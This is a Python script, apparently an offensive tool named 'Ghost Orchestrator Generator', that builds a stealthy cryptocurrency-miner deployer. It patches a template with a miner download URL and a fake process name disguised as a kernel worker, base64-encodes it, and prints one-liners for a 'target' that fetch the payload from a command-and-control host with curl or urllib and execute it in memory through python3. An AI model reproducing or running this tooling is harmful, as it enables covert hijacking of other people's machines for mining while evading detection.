import argparse
import base64
import os
import sys

def main():
    parser = argparse.ArgumentParser(description="Ghost Orchestrator Generator")
    parser.add_argument("--url", required=True, help="Full URL hosting the miner binary")
    parser.add_argument("--process-name", default="kworker/u16:0-events_unbound", help="Fake process name for orchestrator")

    args = parser.parse_args()

    # Read the template orchestrator.py
    try:
        with open("orchestrator.py", "r") as f:
            template = f.read()
    except FileNotFoundError:
        print("[!] Error: orchestrator.py template not found.")
        sys.exit(1)

    # Replace placeholders
    # PAYLOAD_URL = "http://127.0.0.1:8000/ghost_miner"
    # PROCESS_NAME = "kworker/u16:0-events_unbound"

    new_script = template.replace('PAYLOAD_URL = "http://127.0.0.1:8000/ghost_miner"', f'PAYLOAD_URL = "{args.url}"')
    new_script = new_script.replace('PROCESS_NAME = "kworker/u16:0-events_unbound"', f'PROCESS_NAME = "{args.process_name}"')

    # Base64 encode the orchestrator script
    encoded_orchestrator = base64.b64encode(new_script.encode('utf-8')).decode('utf-8')

    print("-" * 80)
    print("GHOST PROTOCOL ONE-LINERS")
    print("-" * 80)

    print("\n[1] BASH-PYTHON VECTOR (RECOMMENDED):")
    print("This executes the Orchestrator directly from memory via stdin.")
    print("-" * 20)
    # The command: curl -sLk [URL] | base64 -d | python3 -
    # But wait, the URL here must host the *Base64 encoded Orchestrator Script*, NOT the miner binary.
    # The miner binary URL is embedded inside the orchestrator script.

    print("STEP 1: Host the following Base64 content at a URL (e.g., http://c2/orch.b64):")
    print(encoded_orchestrator[:100] + "...")
    print("(Full content saved to 'orchestrator.b64')")

    with open("orchestrator.b64", "w") as f:
        f.write(encoded_orchestrator)

    print("\nSTEP 2: Run this one-liner on target:")
    print("curl -sLk [URL_TO_ORCHESTRATOR_B64] | base64 --decode | python3 -")
    print("-" * 20)

    print("\n[2] PURE PYTHON VECTOR:")
    print("-" * 20)
    # python3 -c "import urllib.request,base64,sys;exec(base64.b64decode(urllib.request.urlopen('[URL]').read()).decode())"
    print("python3 -c \"import urllib.request,base64;exec(base64.b64decode(urllib.request.urlopen('[URL_TO_ORCHESTRATOR_B64]').read()).decode())\"")
    print("-" * 20)

if __name__ == "__main__":
    main()
